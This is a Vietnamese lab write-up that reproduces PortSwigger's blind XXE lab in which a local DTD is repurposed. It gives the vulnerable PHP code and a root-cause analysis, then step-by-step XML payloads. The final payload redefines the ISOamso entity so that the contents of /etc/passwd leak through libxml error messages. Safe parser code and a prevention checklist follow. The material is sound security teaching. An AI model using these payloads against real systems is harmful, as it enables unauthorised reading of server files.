# Khai thác XXE để lấy dữ liệu bằng cách tái sử dụng Local DTD

## 1. Nguồn gốc và mục tiêu

Lab local này mô phỏng [Exploiting XXE to retrieve data by repurposing a local DTD](https://portswigger.net/web-security/xxe/blind/lab-xxe-trigger-error-message-by-repurposing-local-dtd) của PortSwigger Web Security Academy.

Ứng dụng có tính năng **Check stock** và parse XML nhưng không phản chiếu giá trị external entity trong response thành công. Mục tiêu là tạo parser error chứa nội dung `/etc/passwd`.

Đây là blind XXE dựa trên error message:

- **XXE** xảy ra khi XML parser resolve entity trỏ tới external resource.
- **Blind XXE** là khi parser xử lý entity nhưng application không trả giá trị entity trong normal response.
- **Error-based XXE** dùng parser error như output channel để đưa dữ liệu ra ngoài.
- **Local DTD repurposing** tải DTD đã có sẵn trên server rồi redefine một entity của DTD đó để tạo exploit chain.

Relevant files:

- [Vulnerable source](app/check-stock.php)
- [Final payload](tests/repurpose-local-dtd.xml)
- [Local DTD](dtd/docbookx.dtd)
- [Safe reference](secure-reference/check-stock.php)

## 2. Build và khởi động lab

Mở PowerShell tại topic `XXE`, nơi chứa `docker-compose.yml`:

```powershell
docker compose up --build -d
```

Mở `http://localhost:8004`, chọn product và bấm **Check stock**. Dùng Burp Proxy bắt `POST /check-stock.php`, sau đó gửi tới Repeater.

Dừng lab:

```powershell
docker compose down
```

## 3. Phân tích source và root cause

### 3.1. Untrusted input đi vào XML parser

Request body do attacker kiểm soát được đọc từ `php://input`:

```php
$input = file_get_contents('php://input');
if ($input === '') {
    $input = $_POST['xml'] ?? '';
}
```

Sau đó input đi thẳng vào:

```php
$xml = simplexml_load_string(
    $input,
    'SimpleXMLElement',
    LIBXML_NOENT | LIBXML_DTDLOAD | LIBXML_DTDATTR
);
```

Đây là source-to-parser flow: attacker kiểm soát XML document, gồm `DOCTYPE`, internal entity và external entity declaration.

### 3.2. Parser configuration là root cause đầu tiên

Trong [`app/check-stock.php`](app/check-stock.php#L7):

```php
libxml_use_internal_errors(true);
$xml = simplexml_load_string(
    $input,
    'SimpleXMLElement',
    LIBXML_NOENT | LIBXML_DTDLOAD | LIBXML_DTDATTR
);
```

- `LIBXML_DTDLOAD` cho phép tải external DTD.
- `LIBXML_NOENT` bật entity substitution, khiến reference được resolve thành giá trị.
- `LIBXML_DTDATTR` cho phép xử lý DTD attributes; không phải nguyên nhân chính nhưng không cần thiết cho endpoint này.

Khi XML parser vừa được phép tải DTD từ filesystem vừa được phép expand entity, input như `file:///etc/passwd` có thể khiến server đọc local file. Nếu endpoint gọi URL external, cùng cơ chế còn có thể dẫn tới SSRF.

### 3.3. Verbose parser errors là output sink

Sau parse, code trả nguyên diagnostic của libxml:

```php
$errors = libxml_get_errors();
if ($errors === [] && $xml !== false) {
    exit('In stock');
}

http_response_code(400);
foreach ($errors as $error) {
    $message = trim($error->message);
    if ($message !== '') {
        echo $message . "\n";
    }
}
```

Đây là **dangerous output sink**. Nếu parser cố mở URI không tồn tại có dạng `file:///nonexistent/<data>`, error message có thể chứa URI đó. Khi `<data>` là nội dung `/etc/passwd`, HTTP 400 response trở thành kênh exfiltration.

`LIBXML_NONET` một mình không đủ fix vì nó chủ yếu chặn network access, không đảm bảo chặn `file://`. Cần ngăn DTD/entity processing và không trả raw parser diagnostics cho client.

### 3.4. Root cause chi tiết

Exploit cần ba điều kiện:

1. **Attacker controls XML and DOCTYPE**.
2. **Parser loads external DTD and expands entities**.
3. **Application reflects verbose parser errors**.

Direct file-read vào `<productId>` không hiển thị `/etc/passwd` vì endpoint không phản chiếu entity value. Do đó exploit chuyển từ reflected XXE sang error-based blind XXE: đặt file contents vào tên file không tồn tại, buộc parser tạo error có chứa data.

Local DTD repurposing cần thiết vì parser hạn chế nested parameter entity declaration khi exploit chain được đặt trực tiếp trong internal subset. Ta redefine entity `ISOamso` đã có trong `/usr/share/yelp/dtd/docbookx.dtd`; khi DTD được load, giá trị malicious được dùng trong external DTD context hợp lệ.

### 3.5. Data flow

```mermaid
flowchart TD
    A["Attacker XML body"] --> B["php://input"]
    B --> C["simplexml_load_string"]
    C --> D["LIBXML_DTDLOAD loads local DTD"]
    C --> E["LIBXML_NOENT expands entities"]
    D --> F["ISOamso redefinition"]
    F --> G["%file reads /etc/passwd"]
    G --> H["%eval creates %error"]
    H --> I["%error requests nonexistent path containing file data"]
    I --> J["libxml parser diagnostic"]
    J --> K["Application echoes error message"]
    K --> L["Burp receives /etc/passwd in HTTP 400"]
```

## 4. Reproduce từng bước

### Step 1 — Establish baseline

XML bình thường:

```xml
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
```

Kết quả: `In stock`. Baseline chứng minh endpoint parse XML bình thường và cho known-good response để so sánh.

### Step 2 — Kiểm tra DOCTYPE và internal entity

Gửi harmless internal entity:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
  <!ENTITY marker "XXE_TEST">
]>
<stockCheck><productId>&marker;</productId><storeId>1</storeId></stockCheck>
```

![Internal entity marker](evidence/step-2-marker.png)

Response `Invalid product ID` cho thấy request đã đi qua XML parser và application-level validation; endpoint không reject `DOCTYPE` ngay lập tức. Entity expansion thay `&marker;` thành `XXE_TEST` trước khi application dùng `productId`.

Kết luận: attacker kiểm soát DTD/entity declaration, nhưng normal response chưa phải output channel hữu ích.

### Step 3 — Thử direct XXE file read

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```

![Direct XXE file read](evidence/step-3-direct-xxe.png)

Response vẫn là `Invalid product ID` và không hiển thị `/etc/passwd`. Đây là dấu hiệu blind XXE: parser có thể đã resolve entity, nhưng application không reflect entity value.

| Quan sát | Ý nghĩa |
| --- | --- |
| Response chứa `root:x:...` | Reflected file read có thể hoạt động |
| Response vẫn là application validation | Endpoint có thể blind và cần output channel khác |
| Response chứa parser error | Entity resolution, URI access hoặc XML syntax có vấn đề |

### Step 4 — Xác nhận local external DTD được load

Lab local cung cấp DTD tại path tương tự lab gốc:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  %local_dtd;
]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
```

![Local DTD được load](evidence/step-4-local-dtd.png)

`local_dtd` là parameter entity vì có dấu `%`; nó được reference bên trong DTD thay vì XML content bình thường. `SYSTEM file://` yêu cầu parser đọc resource từ filesystem server. `%local_dtd;` sau đó expand và process external DTD.

DTD có entity:

```dtd
<!ENTITY % ISOamso "&#x2212;">
%ISOamso;
```

Ta đã xác định entity `ISOamso` để redefine ở payload cuối.

### Step 5 — Thử error-based chain và hiểu limitation

Ý tưởng là đọc `/etc/passwd`, đặt contents vào tên file không tồn tại rồi lấy data từ error:

```xml
<!DOCTYPE stockCheck [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY % error SYSTEM 'file:///nonexistent/%file;'>">
  %eval;
  %error;
]>
```

![Nested parameter entity error](evidence/step-5-nested-error.png)

Parser báo: `The entity '%' must immediately follow the '%' in the parameter entity reference.` Khi nested parameter-entity construction nằm trực tiếp trong internal subset, parser từ chối.

Thất bại này có ích: exploit chain cần một external DTD context. Vì vậy, ta redefine entity đã tồn tại trong external DTD rồi load DTD đó.

### Step 6 — Redefine `ISOamso` và hoàn tất exploit

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [
  <!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
  <!ENTITY % ISOamso '
    <!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
    <!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
    &#x25;eval;
    &#x25;error;
  '>
  %local_dtd;
]>
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
```

![Parser error làm lộ passwd](evidence/step-6-passwd.png)

Kết quả HTTP 400 chứa URI có `root:x:0:0:root:/root:/bin/bash` và các dòng khác của `/etc/passwd`.

Payload hoạt động như sau:

1. `local_dtd` trỏ tới DTD đã có trên server.
2. `ISOamso` được redefine trước khi `local_dtd` expand.
3. `%file` đọc `file:///etc/passwd`.
4. `%eval` tạo động entity `%error`, trong đó SYSTEM identifier chứa `%file;`.
5. `%error;` khiến parser mở `file:///nonexistent/<nội dung passwd>`.
6. File không tồn tại nên libxml tạo diagnostic chứa URI đã thử.
7. Application echo diagnostic trong HTTP 400 response.

Các character reference có vai trò cú pháp:

- `&#x25;` decode thành `%`, tạo parameter-entity declaration/reference sau outer value expansion.
- `&#x26;#x25;` tạo text `&#x25;`, sau đó trở thành `%` trong declaration động.
- `&#x27;` decode thành single quote để không kết thúc string SYSTEM quá sớm.

Chúng không chỉ là obfuscation; chúng giữ DTD syntax hợp lệ qua nhiều parsing stage.

## 5. Code vulnerable và code an toàn

Vulnerable source là [`app/check-stock.php`](app/check-stock.php):

```php
// VULNERABLE: load external DTD và expand attacker-controlled entities.
$xml = simplexml_load_string(
    $input,
    'SimpleXMLElement',
    LIBXML_NOENT | LIBXML_DTDLOAD | LIBXML_DTDATTR
);

// VULNERABLE: echo raw parser diagnostic có thể chứa local-file data.
foreach ($errors as $error) {
    $message = trim($error->message);
    if ($message !== '') {
        echo $message . "\n";
    }
}
```

Safe reference là [`secure-reference/check-stock.php`](secure-reference/check-stock.php), không được copy vào webroot vulnerable.

| Security concern | Code vulnerable | Code an toàn |
| --- | --- | --- |
| External DTD | Bật `LIBXML_DTDLOAD` | Không bật DTD loading |
| Entity expansion | Bật `LIBXML_NOENT` | `substituteEntities = false` |
| External resource | Không disable resolve externals | `resolveExternals = false` |
| DOCTYPE | Chấp nhận không có policy rõ ràng | Reject trước và sau parse |
| Parser errors | Echo raw libxml message | Trả generic client error |
| Input validation | Không validate strict ID | Chỉ cho phép ID dạng số |

Code parser an toàn:

```php
$input = file_get_contents('php://input');
if ($input === '' || preg_match('/<!DOCTYPE\\b/i', $input) === 1) {
    http_response_code(400);
    exit('Invalid stock request.');
}

$document = new DOMDocument();
$document->resolveExternals = false;
$document->substituteEntities = false;

// SAFE: không bật NOENT, DTDLOAD hoặc DTDATTR cho untrusted XML.
$parsed = $document->loadXML(
    $input,
    LIBXML_NONET | LIBXML_NOERROR | LIBXML_NOWARNING
);

if (!$parsed || $document->doctype !== null) {
    http_response_code(400);
    exit('Invalid stock request.');
}
```

`LIBXML_NONET` chỉ là defense in depth cho network access; nó không thay thế việc chặn DTD/entity processing vì không đảm bảo ngăn `file://` local access.

## 6. Data flow chi tiết

```mermaid
flowchart TD
    A["Attacker XML body"] --> B["php://input"]
    B --> C["simplexml_load_string"]
    C --> D["LIBXML_DTDLOAD loads local DTD"]
    C --> E["LIBXML_NOENT expands entities"]
    D --> F["ISOamso redefinition"]
    F --> G["%file reads /etc/passwd"]
    G --> H["%eval creates %error"]
    H --> I["%error requests nonexistent path containing data"]
    I --> J["libxml diagnostic"]
    J --> K["Application echoes error"]
    K --> L["Burp receives passwd in HTTP 400"]
```

Exploit chain yêu cầu đủ ba điều kiện:

```text
Attacker kiểm soát XML/DOCTYPE
        +
Parser load external DTD và expand entity
        +
Application trả verbose parser diagnostic
        =
Blind XXE → local file disclosure qua error message
```

## 7. Checklist phòng ngừa

1. Ưu tiên JSON hoặc form data nếu endpoint chỉ cần `productId` và `storeId`.
2. Reject `DOCTYPE` trước khi parse untrusted XML.
3. Không bật `LIBXML_NOENT`, `LIBXML_DTDLOAD` hoặc `LIBXML_DTDATTR` cho XML do client kiểm soát.
4. Đặt `resolveExternals` và `substituteEntities` thành `false`.
5. Trả generic error cho client; chỉ log parser details ở server.
6. Validate root element và cả hai identifier.
7. Chạy service với least privilege và không lưu secret không cần thiết trong filesystem container.

## 8. Kết luận

Điều tra không bắt đầu bằng payload cuối. Nó đi từ baseline, kiểm tra DOCTYPE/entity, thử direct file read, xác định blind response, xác nhận local DTD, thử nested entity thất bại và cuối cùng redefine `ISOamso` để tạo error-based exfiltration.

Khi attacker kiểm soát XML, parser load/expand external entity và application trả verbose parser error, blind XXE có thể trở thành local file disclosure.
